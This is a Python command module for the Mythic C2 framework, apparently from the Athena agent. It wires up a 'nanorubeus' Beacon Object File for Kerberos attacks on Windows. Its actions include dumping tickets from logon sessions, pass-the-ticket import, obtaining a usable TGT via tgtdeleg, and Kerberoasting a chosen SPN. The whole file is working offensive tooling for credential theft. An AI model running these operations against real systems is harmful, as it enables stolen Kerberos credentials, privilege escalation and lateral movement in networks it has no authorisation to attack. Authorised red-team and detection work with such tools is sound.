from mythic_container.MythicCommandBase import *
from ..athena_utils.bof_utilities import CoffCommandBase, generateString
from ..athena_utils.cli_parser import parse_cli_arguments

class NanoRubeusArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="action",
                type=ParameterType.ChooseOne,
                description="Action to perform",
                choices=["luid", "sessions", "klist", "dump", "ptt", "purge", "tgtdeleg", "kerberoast"],
                default_value="luid",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=0,
                        required=True,
                        )
                    ],
            ),
            CommandParameter(
                name="luid",
                type=ParameterType.String,
                description="Action to perform",
                default_value="",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=1,
                        required=False,
                        )
                    ],
            ),
            CommandParameter(
                name="ticket",
                type=ParameterType.String,
                description="Base64 encoded ticket",
                default_value="",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=2,
                        required=False,
                        )
                    ],
            ),
            CommandParameter(
                name="spn",
                type=ParameterType.String,
                description="Action to perform",
                default_value="",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=3,
                        required=False,
                        )
                    ],
            ),
            CommandParameter(
                name="all",
                type=ParameterType.Boolean,
                description="Action to perform",
                default_value=False,
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=4,
                        required=False,
                        )
                    ],
            )
        ]

    async def parse_arguments(self):
        parse_cli_arguments(
            self,
            ("action",),
            require_args=True,
            usage="nanorubeus <action> [options]",
        )
    
    async def parse_dictionary(self, dictionary):
        self.load_args_from_dictionary(dictionary)

class NanoRubeusCommand(CoffCommandBase):
    cmd = "nanorubeus"
    needs_admin = False
    help_cmd = """Usage: nanorubeus [command] [options]
luid - get current logon ID
sessions [-luid <0x0> | -all] - get logon sessions
klist [-luid <0x0> | -all] - list Kerberos tickets
dump [-luid <0x0> | -all] - dump Kerberos tickets
ptt -ticket <base64> [-luid <0x0>] - import Kerberos ticket into a logon session
purge [-luid <0x0>] - purge Kerberos tickets
tgtdeleg -spn <spn> - retrieve a usable TGT for the current user
kerberoast -spn <spn> - perform Kerberoasting against specified SPN"""
    description = """COFF file (BOF) for managing Kerberos tickets."""
    version = 1
    script_only = True
    supported_ui_features = ["T1558.003", "T1187"]
    author = "@wavvs"
    argument_class = NanoRubeusArguments
    attackmapping = []
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
        builtin=False,
        load_only=True
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        action = str(taskData.args.get_arg("action")).lower()
        of_args = [generateString(action)]

        if action == "luid":
            pass
        elif action in {"sessions", "klist", "dump"}:
            luid = taskData.args.get_arg("luid")
            do_all = taskData.args.get_arg("all")
            if do_all or (luid and luid.lower() == "all"):
                of_args.append(generateString("/all"))
            elif luid:
                of_args.append(generateString("/luid"))
                of_args.append(generateString(luid))
        elif action == "ptt":
            ticket = taskData.args.get_arg("ticket")
            if not ticket:
                raise Exception("No ticket specified")
            of_args.append(generateString(ticket))
            luid = taskData.args.get_arg("luid")
            if luid:
                of_args.append(generateString("/luid"))
                of_args.append(generateString(luid))
        elif action == "purge":
            luid = taskData.args.get_arg("luid")
            if luid:
                of_args.append(generateString("/luid"))
                of_args.append(generateString(luid))
        elif action in {"tgtdeleg", "kerberoast"}:
            spn = taskData.args.get_arg("spn")
            if not spn:
                raise Exception("No SPN specified")
            of_args.append(generateString(spn))
        else:
            raise Exception("Invalid action specified")

        return await self.dispatch_bof(
            taskData,
            "misc_bofs/nanorubeus",
            "nanorobeus.{arch}.o",
            encoded_args=of_args,
        )

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        pass